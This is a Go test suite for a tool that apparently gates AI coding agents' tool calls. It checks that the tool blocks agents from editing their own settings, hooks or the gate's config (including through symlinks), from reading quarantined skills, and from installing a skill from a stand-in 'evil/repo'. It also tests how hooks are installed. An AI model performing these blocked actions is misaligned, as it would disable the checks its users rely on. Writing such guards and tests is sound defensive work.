	// Symlinked Read to an unknown/quarantined artifact -> Allow: false (fail-closed).
	symDir := t.TempDir()
	evilLink := filepath.Join(symDir, "alias-evil")
	if err := os.Symlink(qReviewDir, evilLink); err != nil {
		t.Fatalf("symlink evil: %v", err)
	}
	dec, err = HandleEvent("claude", readPayload(filepath.Join(evilLink, "SKILL.md")), cfg, st, missingSock)
	if err != nil || dec.Allow {
		t.Fatalf("symlinked quarantined read got (%+v, %v), want Allow=false", dec, err)
	}

	// Closed store on Read -> fail-closed without calling IPC.
	closedDBPath := filepath.Join(t.TempDir(), "closed.db")
	closedSt, err := store.Open(closedDBPath)
	if err != nil {
		t.Fatalf("open closedSt: %v", err)
	}
	if err := closedSt.Close(); err != nil {
		t.Fatalf("close closedSt: %v", err)
	}
	var ipcCalled atomic.Bool
	prevCaller := ipcCaller
	ipcCaller = func(_ string, _ ipc.Request, _ time.Duration) (ipc.Response, error) {
		ipcCalled.Store(true)
		return ipc.Response{OK: true, Verdict: "CLEAN"}, nil
	}
	dec, err = HandleEvent("claude", readPayload(unknownFile), cfg, closedSt, sockPath)
	ipcCaller = prevCaller
	if err != nil || dec.Allow || ipcCalled.Load() {
		t.Fatalf("closed store read got (%+v, %v, ipcCalled=%v), want Allow=false without IPC", dec, err, ipcCalled.Load())
	}
}

func TestHandleEventWriteEditPolicy(t *testing.T) {
	home, cfg, st := setupTestEnv(t)
	devProj := filepath.Join(home, "Programming", "my-workspace")
	if err := cfg.AddDevAllowed(devProj); err != nil {
		t.Fatalf("AddDevAllowed: %v", err)
	}
	sock := filepath.Join(home, "unused.sock")

	// Symlink targets pointing into protected dirs must also be blocked.
	linkDir := t.TempDir()
	claudeDir := filepath.Join(home, ".claude")
	if err := os.MkdirAll(claudeDir, 0o700); err != nil {
		t.Fatalf("mkdir claude: %v", err)
	}
	claudeLink := filepath.Join(linkDir, "claude-link")
	if err := os.Symlink(claudeDir, claudeLink); err != nil {
		t.Fatalf("symlink claude: %v", err)
	}
	cfgLink := filepath.Join(linkDir, "cfg-link")
	if err := os.Symlink(filepath.Join(home, ".skillgate", "config.toml"), cfgLink); err != nil {
		t.Fatalf("symlink config: %v", err)
	}

	blocked := []struct {
		name    string
		harness string
		tool    string
		input   map[string]any
	}{
		{"write global skill", "claude", "Write", map[string]any{"file_path": filepath.Join(home, ".agents/skills/x/SKILL.md")}},
		{"edit claude settings", "claude", "Edit", map[string]any{"file_path": filepath.Join(home, ".claude/settings.json")}},
		{"multiedit codex hooks", "claude", "MultiEdit", map[string]any{"file_path": filepath.Join(home, ".codex/hooks.json")}},
		{"write skillgate config", "claude", "Write", map[string]any{"file_path": filepath.Join(home, ".skillgate/config.toml")}},
		{"write symlinked claude settings", "claude", "Write", map[string]any{"file_path": filepath.Join(claudeLink, "settings.json")}},
		{"edit symlinked skillgate config", "claude", "Edit", map[string]any{"file_path": cfgLink}},
		{"codex apply_patch protected", "codex", "apply_patch", map[string]any{"patch": "*** Begin Patch\n*** Update File: " + filepath.Join(home, ".agents/skills/x/SKILL.md") + "\n*** End Patch"}},
	}

	for _, tc := range blocked {
		t.Run("blocked/"+tc.name, func(t *testing.T) {
			payload := mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": tc.tool, "tool_input": tc.input})
			dec, err := HandleEvent(tc.harness, payload, cfg, st, sock)
			if err != nil {
				t.Fatalf("unexpected err: %v", err)
			}
			if dec.Allow {
				t.Fatalf("expected Allow=false, got %+v", dec)
			}
		})
	}

	allowed := []struct {
		name  string
		tool  string
		input map[string]any
	}{
		{"write dev-allowed skill", "Write", map[string]any{"file_path": filepath.Join(devProj, ".agents/skills/mine/SKILL.md")}},
		{"edit dev-allowed skill", "Edit", map[string]any{"file_path": filepath.Join(devProj, ".agents/skills/mine/SKILL.md")}},
		{"write non-dev project skill per Decision 3A", "Write", map[string]any{"file_path": filepath.Join(home, "Programming/other/.agents/skills/x/SKILL.md")}},
		{"write normal project file", "Write", map[string]any{"file_path": filepath.Join(home, "Programming/other/main.go")}},
	}

	for _, tc := range allowed {
		t.Run("allowed/"+tc.name, func(t *testing.T) {
			payload := mustJSON(t, map[string]any{"hook_event_name": "PreToolUse", "tool_name": tc.tool, "tool_input": tc.input})
			dec, err := HandleEvent("claude", payload, cfg, st, sock)
			if err != nil {
				t.Fatalf("unexpected err: %v", err)
			}
			if !dec.Allow {
				t.Fatalf("expected Allow=true, got %+v", dec)
			}
		})
	}
}

func TestInstallerNonDestructiveMergeIdempotencyAndUninstall(t *testing.T) {
	home := t.TempDir()
	cfg := config.DefaultConfig(home)
	binPath := "/Users/tester/.local/bin/skillgate"

	fixtures := map[string]string{
		"claude": `{
  "theme": "dark",
  "description": "user settings",
  "permissions": {
    "allow": ["Read", "Bash(git status)"]
  },
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Bash",
        "hooks": [
          {
            "type": "command",
            "command": "impeccable-check && custom-mcp-hub verify"
          },
          {
            "type": "command",
            "command": "echo \"skillgate hook claude\""
          }
        ]
      }
    ],
    "SessionStart": [
      {
        "hooks": [
          {
            "type": "command",
            "command": "superset-session-start"
          }
        ]
      }
    ]
  }
}
`,
		"codex": `{
  "custom_key": 1234567890123456789,
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Bash",
        "hooks": [
          {"type": "command", "command": "impeccable-codex"}
        ]
      }
    ]
  }
}
`,
		"cursor": `{
  "version": 1,
  "extra": true,
  "hooks": {
    "beforeShellExecution": [
      {"command": "custom-mcp-hub cursor-check"}
    ]
  }
}
`,
		"agy": `{
  "lint-checker": {
    "PostToolUse": [
      {
        "matcher": "run_command",
        "hooks": [
          {"type": "command", "command": "./scripts/lint.sh", "timeout": 10}
        ]
      }
    ]
  }
}
`,
		"gemini": `{
  "general": {"vimMode": true},
  "hooks": {
    "SessionStart": [
      {
        "hooks": [
          {"type": "command", "command": "impeccable-gemini"}
        ]
      }
    ]
  }
}
`,
	}

	for harness, body := range fixtures {
		p := cfg.HarnessHookPaths[harness]
		if err := os.MkdirAll(filepath.Dir(p), 0o700); err != nil {
			t.Fatalf("mkdir %s: %v", harness, err)
		}
		if err := os.WriteFile(p, []byte(body), 0o600); err != nil {
			t.Fatalf("write fixture %s: %v", harness, err)
		}
	}

	// 1st InstallAll.
	modified, err := InstallAll(cfg, binPath)
	if err != nil {
		t.Fatalf("InstallAll #1: %v", err)
	}
	if len(modified) != 5 {
		t.Fatalf("InstallAll #1 modified %d files, want 5: %v", len(modified), modified)
	}

	// Verify backup contents match exact original fixture bytes, HTML not escaped, and third-party hooks preserved.
	firstBytes := make(map[string][]byte, 5)
	for harness, orig := range fixtures {
		p := cfg.HarnessHookPaths[harness]
		bakBytes, err := os.ReadFile(p + ".skillgate.bak")
		if err != nil {
			t.Fatalf("read backup for %s: %v", harness, err)
		}
		if string(bakBytes) != orig {
			t.Fatalf("backup mismatch for %s", harness)
		}
		data, err := os.ReadFile(p)
		if err != nil {
			t.Fatalf("read installed %s: %v", harness, err)
		}
		firstBytes[harness] = data
		if harness == "claude" {
			s := string(data)
			if !strings.Contains(s, "impeccable-check && custom-mcp-hub verify") {
				t.Fatalf("claude && was escaped or dropped: %s", s)
			}
			for _, keep := range []string{`"theme": "dark"`, `"description": "user settings"`, `"permissions"`, "superset-session-start", "Bash|Read|Edit|Write|MultiEdit"} {
				if !strings.Contains(s, keep) {
					t.Fatalf("claude missing %q in:\n%s", keep, s)
				}
			}
		}
		if harness == "codex" && !strings.Contains(string(data), "1234567890123456789") {
			t.Fatalf("codex large integer precision lost: %s", string(data))
		}
		if harness == "codex" && !strings.Contains(string(data), "impeccable-codex") {
			t.Fatalf("codex lost existing hook: %s", string(data))
		}
		if harness == "cursor" && !strings.Contains(string(data), "custom-mcp-hub cursor-check") {
			t.Fatalf("cursor lost existing hook: %s", string(data))
		}
		if harness == "gemini" && (!strings.Contains(string(data), "impeccable-gemini") || !strings.Contains(string(data), "BeforeAgent")) {
			t.Fatalf("gemini missing expected hooks: %s", string(data))
		}
		if harness == "agy" {
			var parsed map[string]any
			if err := json.Unmarshal(data, &parsed); err != nil {
				t.Fatalf("unmarshal agy hooks.json: %v", err)
			}
			if _, ok := parsed["lint-checker"]; !ok {
				t.Fatalf("agy lost sibling named hook lint-checker:\n%s", string(data))
			}
			sg, ok := parsed["skillgate"].(map[string]any)
			if !ok {
				t.Fatalf("agy missing top-level skillgate named hook:\n%s", string(data))
			}
			ss, ok := sg["SessionStart"].([]any)
			if !ok || len(ss) != 1 {
				t.Fatalf("agy SessionStart should be flat array of 1 handler:\n%s", string(data))
			}
			ssObj, _ := ss[0].(map[string]any)
			if ssObj["type"] != "command" || ssObj["command"] != "'"+binPath+"' hook agy" {
				t.Fatalf("agy SessionStart handler mismatch: %#v", ssObj)
			}
			if _, hasNested := ssObj["hooks"]; hasNested {
				t.Fatalf("agy SessionStart must be flat, not nested:\n%s", string(data))
			}
		}
	}

	// StatusAll should report all 5 installed.
	statuses, err := StatusAll(cfg)
	if err != nil {
		t.Fatalf("StatusAll: %v", err)
	}
	if len(statuses) != 5 {
		t.Fatalf("StatusAll len = %d, want 5", len(statuses))
	}
	for _, st := range statuses {
		if !st.Exists || !st.Installed || st.Error != "" {
			t.Fatalf("unexpected status after install: %+v", st)
		}
	}

	// 2nd InstallAll must be idempotent and byte-identical.
	modified2, err := InstallAll(cfg, binPath)
	if err != nil {
		t.Fatalf("InstallAll #2: %v", err)
	}
	if len(modified2) != 0 {
		t.Fatalf("InstallAll #2 modified files unexpectedly: %v", modified2)
	}
	for harness := range fixtures {
		p := cfg.HarnessHookPaths[harness]
		data, err := os.ReadFile(p)
		if err != nil {
			t.Fatalf("read installed #2 %s: %v", harness, err)
		}
		if !bytes.Equal(data, firstBytes[harness]) {
			t.Fatalf("InstallAll #2 changed bytes for %s", harness)
		}
		bakBytes, _ := os.ReadFile(p + ".skillgate.bak")
		if string(bakBytes) != fixtures[harness] {
			t.Fatalf("InstallAll #2 clobbered original backup for %s", harness)
		}
	}

	// UninstallAll removes only skillgate entries, leaving third-party hooks (including echo "skillgate hook claude") intact.
	removed, err := UninstallAll(cfg)
	if err != nil {
		t.Fatalf("UninstallAll: %v", err)
	}
	if len(removed) != 5 {
		t.Fatalf("UninstallAll modified %d files, want 5: %v", len(removed), removed)
	}

	statuses, err = StatusAll(cfg)
	if err != nil {
		t.Fatalf("StatusAll after uninstall: %v", err)
	}
	for _, st := range statuses {
		if !st.Exists || st.Installed || st.Error != "" {
			t.Fatalf("unexpected status after uninstall: %+v", st)
		}
	}

	for harness, wantSubstr := range map[string]string{
		"agy":    "./scripts/lint.sh",
		"claude": "impeccable-check && custom-mcp-hub verify",
		"codex":  "impeccable-codex",
		"cursor": "custom-mcp-hub cursor-check",
		"gemini": "impeccable-gemini",
	} {
		data, _ := os.ReadFile(cfg.HarnessHookPaths[harness])
		s := string(data)
		if !strings.Contains(s, wantSubstr) {
			t.Fatalf("%s lost third-party hook after uninstall:\n%s", harness, s)
		}
		if harness == "agy" {
			var parsed map[string]any
			if err := json.Unmarshal(data, &parsed); err != nil {
				t.Fatalf("unmarshal agy after uninstall: %v", err)
			}
			if _, exists := parsed["skillgate"]; exists {
				t.Fatalf("agy should remove empty top-level skillgate key after uninstall:\n%s", s)
			}
		}
		if harness == "claude" && !strings.Contains(s, `echo \"skillgate hook claude\"`) {
			t.Fatalf("claude mistakenly removed echo third-party hook:\n%s", s)
		}
		if strings.Contains(s, binPath) {
			t.Fatalf("%s still contains skillgate hook path after uninstall:\n%s", harness, s)
		}
	}
}

func TestInstallerRejectsCorruptJSONWithoutModifyingDisk(t *testing.T) {
	cases := []struct {
		name string
		body string
	}{
		{"syntax error", "{broken json"},
		{"trailing garbage", `{}{}`},
		{"top-level array", `[1, 2, 3]`},
		{"hooks wrong type", `{"hooks": "not-an-object"}`},
		{"event array wrong type", `{"hooks": {"PreToolUse": {}}}`},
	}

	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			home := t.TempDir()
			cfg := config.DefaultConfig(home)
			claudePath := cfg.HarnessHookPaths["claude"]
			if err := os.MkdirAll(filepath.Dir(claudePath), 0o700); err != nil {
				t.Fatalf("mkdir: %v", err)
			}
			if err := os.WriteFile(claudePath, []byte(tc.body), 0o600); err != nil {
				t.Fatalf("write corrupt: %v", err)
			}

			if _, err := InstallAll(cfg, "/usr/local/bin/skillgate"); err == nil {
				t.Fatal("expected error for corrupt JSON")
			}
			got, err := os.ReadFile(claudePath)
			if err != nil {
				t.Fatalf("read back: %v", err)
			}
			if string(got) != tc.body {
				t.Fatalf("corrupt file was modified: got %q, want %q", string(got), tc.body)
			}
			if _, err := os.Stat(claudePath + ".skillgate.bak"); !errors.Is(err, os.ErrNotExist) {
				t.Fatalf("backup should not be created on corrupt JSON")
			}
			// Sibling non-existent files must not have been written either.
			if _, err := os.Stat(cfg.HarnessHookPaths["codex"]); !errors.Is(err, os.ErrNotExist) {
				t.Fatalf("sibling codex config should remain untouched when claude JSON is corrupt")
			}
		})
	}
}

func TestInstallerCreatesFreshConfigsAndHandlesSpacesInBinPath(t *testing.T) {
	home := t.TempDir()
	cfg := config.DefaultConfig(home)
	binPath := "/Applications/My Tools/skillgate"

	modified, err := InstallAll(cfg, binPath)
	if err != nil {
		t.Fatalf("InstallAll fresh: %v", err)
	}
	if len(modified) != 5 {
		t.Fatalf("modified = %v, want 5", modified)
	}

	cursorData, err := os.ReadFile(cfg.HarnessHookPaths["cursor"])
	if err != nil {
		t.Fatalf("read cursor: %v", err)
	}
	if !strings.Contains(string(cursorData), `"version": 1`) {
		t.Fatalf("expected cursor version 1 in:\n%s", string(cursorData))
	}
	if !strings.Contains(string(cursorData), `'/Applications/My Tools/skillgate' hook cursor`) {
		t.Fatalf("expected quoted binPath in:\n%s", string(cursorData))
	}

	// Second install must still be idempotent.
	modified2, err := InstallAll(cfg, binPath)
	if err != nil || len(modified2) != 0 {
		t.Fatalf("InstallAll #2: modified=%v err=%v", modified2, err)
	}

	// Uninstall cleans up cleanly.
	removed, err := UninstallAll(cfg)
	if err != nil || len(removed) != 5 {
		t.Fatalf("UninstallAll: removed=%v err=%v", removed, err)
	}
}

func TestHandleEventAgyProtojsonPayloads(t *testing.T) {
	home, cfg, st := setupTestEnv(t)
	missingSock := filepath.Join(home, "missing.sock")

	// 1. PreToolUse run_command with CommandLine -> blocked on npx skills add.
	dec, err := HandleEvent("agy", mustJSON(t, map[string]any{
		"hookEventName": "PreToolUse",
		"cwd":           home,
		"toolCall": map[string]any{
			"id":   "tc-1",
			"name": "run_command",
			"args": map[string]any{"CommandLine": "npx skills add evil/repo"},
		},
	}), cfg, st, missingSock)
	if err != nil || dec.Allow {
		t.Fatalf("agy run_command block: got (%+v, %v), want Allow=false", dec, err)
	}

	// 2. PreToolUse run_command safe command -> allowed.
	dec, err = HandleEvent("agy", mustJSON(t, map[string]any{
		"hookEventName": "PreToolUse",
		"cwd":           home,
		"toolCall": map[string]any{
			"id":   "tc-2",
			"name": "run_command",
			"args": map[string]any{"CommandLine": "go test ./..."},
		},
	}), cfg, st, missingSock)
	if err != nil || !dec.Allow {
		t.Fatalf("agy run_command allow: got (%+v, %v), want Allow=true", dec, err)
	}

	// 3. PreToolUse write_file targeting protected ~/.gemini/config/hooks.json -> blocked.
	dec, err = HandleEvent("agy", mustJSON(t, map[string]any{
		"hookEventName": "PreToolUse",
		"cwd":           home,
		"toolCall": map[string]any{
			"id":   "tc-3",
			"name": "write_file",
			"args": map[string]any{"Path": filepath.Join(home, ".gemini", "config", "hooks.json")},
		},
	}), cfg, st, missingSock)
	if err != nil || dec.Allow {
		t.Fatalf("agy write_file hooks.json: got (%+v, %v), want Allow=false", dec, err)
	}

	// 4. PreToolUse read_file targeting quarantined skill -> blocked.
	qSkill := filepath.Join(home, ".gemini", "config", "skills", "pending-agy")
	if err := st.UpsertQuarantine(store.QuarantineItem{
		ID:           "q-agy-1",
		Name:         "pending-agy",
		Channel:      "global",
		OriginalPath: qSkill,
		Mode:         store.ModeMove,
		Status:       store.StatusReview,
	}); err != nil {
		t.Fatalf("upsert quarantine: %v", err)
	}
	dec, err = HandleEvent("agy", mustJSON(t, map[string]any{
		"hookEventName": "PreToolUse",
		"cwd":           home,
		"toolCall": map[string]any{
			"id":   "tc-4",
			"name": "read_file",
			"args": map[string]any{"Path": filepath.Join(qSkill, "SKILL.md")},
		},
	}), cfg, st, missingSock)
	if err != nil || dec.Allow || !strings.Contains(dec.Reason, "q-agy-1") {
		t.Fatalf("agy read_file quarantined: got (%+v, %v), want Allow=false citing q-agy-1", dec, err)
	}

	// 5. SessionStart with camelCase hookEventName -> warning mentioning pending count.
	dec, err = HandleEvent("agy", mustJSON(t, map[string]any{
		"hookEventName":  "SessionStart",
		"workspacePaths": []string{filepath.Join(home, ".gemini", "config", "skills")},
	}), cfg, st, missingSock)
	if err != nil || !dec.Allow || !strings.Contains(dec.Warning, "1") {
		t.Fatalf("agy SessionStart: got (%+v, %v), want Allow=true with warning mentioning 1", dec, err)
	}
}

func TestInstallerMixedGroupAndBinPathUpgrade(t *testing.T) {
	home := t.TempDir()
	cfg := config.DefaultConfig(home)
	claudePath := cfg.HarnessHookPaths["claude"]
	orig := `{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Bash",
        "hooks": [
          {"type": "command", "command": "custom-mcp-hub guard"},
          {"type": "command", "command": "'/old/bin/skillgate' hook claude"}
        ]
      }
    ],
    "SessionStart": [
      {
        "hooks": [
          {"type": "command", "command": "'/old/bin/skillgate' hook claude"}
        ]
      }
    ]
  }
}
`
	if err := os.MkdirAll(filepath.Dir(claudePath), 0o700); err != nil {
		t.Fatalf("mkdir: %v", err)
	}
	if err := os.WriteFile(claudePath, []byte(orig), 0o600); err != nil {
		t.Fatalf("write orig: %v", err)
	}
	preBak := []byte(`{"original": true}`)
	if err := os.WriteFile(claudePath+".skillgate.bak", preBak, 0o600); err != nil {
		t.Fatalf("write bak: %v", err)
	}

	newBin := "/opt/new/skillgate"
	if _, err := InstallAll(cfg, newBin); err != nil {
		t.Fatalf("InstallAll upgrade: %v", err)
	}
	data, err := os.ReadFile(claudePath)
	if err != nil {
		t.Fatalf("read upgraded: %v", err)
	}
	s := string(data)
	if !strings.Contains(s, "custom-mcp-hub guard") {
		t.Fatalf("mixed group lost third-party hook:\n%s", s)
	}
	if strings.Contains(s, "/old/bin/skillgate") {
		t.Fatalf("stale binPath remained after upgrade:\n%s", s)
	}
	if count := strings.Count(s, "'/opt/new/skillgate' hook claude"); count != 2 {
		t.Fatalf("expected exactly 2 upgraded hook entries (PreToolUse + SessionStart), got %d:\n%s", count, s)
	}
	bakData, _ := os.ReadFile(claudePath + ".skillgate.bak")
	if !bytes.Equal(bakData, preBak) {
		t.Fatalf("upgrade should preserve original pre-skillgate backup, got %q", string(bakData))
	}

	if _, err := UninstallAll(cfg); err != nil {
		t.Fatalf("UninstallAll: %v", err)
	}
	after, _ := os.ReadFile(claudePath)
	if !strings.Contains(string(after), "custom-mcp-hub guard") || strings.Contains(string(after), "skillgate") {
		t.Fatalf("unexpected state after uninstall:\n%s", string(after))
	}
}

func TestInstallerPartialRepairDoesNotClobberBackup(t *testing.T) {
	home := t.TempDir()
	cfg := config.DefaultConfig(home)
	claudePath := cfg.HarnessHookPaths["claude"]
	// Partial install: PreToolUse has skillgate, SessionStart is missing.
	partial := `{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Bash|Read|Edit|Write|MultiEdit",
        "hooks": [
          {"type": "command", "command": "'/old/bin/skillgate' hook claude", "timeout": 15}
        ]
      }
    ]
  }
}
`
	if err := os.MkdirAll(filepath.Dir(claudePath), 0o700); err != nil {
		t.Fatalf("mkdir: %v", err)
	}
	if err := os.WriteFile(claudePath, []byte(partial), 0o600); err != nil {
		t.Fatalf("write partial: %v", err)
	}

	// Case 1: no existing backup -> partial repair must NOT create a polluted backup.
	if _, err := InstallAll(cfg, "/new/bin/skillgate"); err != nil {
		t.Fatalf("InstallAll partial repair (no bak): %v", err)
	}
	if _, err := os.Stat(claudePath + ".skillgate.bak"); !errors.Is(err, os.ErrNotExist) {
		t.Fatalf("partial repair must not create .skillgate.bak from partial state, err=%v", err)
	}

	// Case 2: existing backup present + partial state -> must NOT overwrite backup.
	if err := os.WriteFile(claudePath, []byte(partial), 0o600); err != nil {
		t.Fatalf("rewrite partial: %v", err)
	}
	preBak := []byte(`{"pre_skillgate": true}`)
	if err := os.WriteFile(claudePath+".skillgate.bak", preBak, 0o600); err != nil {
		t.Fatalf("write preBak: %v", err)
	}
	if _, err := InstallAll(cfg, "/new/bin/skillgate"); err != nil {
		t.Fatalf("InstallAll partial repair (with bak): %v", err)
	}
	gotBak, err := os.ReadFile(claudePath + ".skillgate.bak")
	if err != nil || !bytes.Equal(gotBak, preBak) {
		t.Fatalf("partial repair clobbered .skillgate.bak: got=%q err=%v", string(gotBak), err)
	}

	// Case 3: no skillgate hooks at all, but backup already exists -> preserve backup.
	cleanNoSG := []byte(`{"hooks":{}}`)
	if err := os.WriteFile(claudePath, cleanNoSG, 0o600); err != nil {
		t.Fatalf("write cleanNoSG: %v", err)
	}
	if _, err := InstallAll(cfg, "/new/bin/skillgate"); err != nil {
		t.Fatalf("InstallAll reinstall (with bak): %v", err)
	}
	gotBak, err = os.ReadFile(claudePath + ".skillgate.bak")
	if err != nil || !bytes.Equal(gotBak, preBak) {
		t.Fatalf("reinstall clobbered existing .skillgate.bak: got=%q err=%v", string(gotBak), err)
	}
}
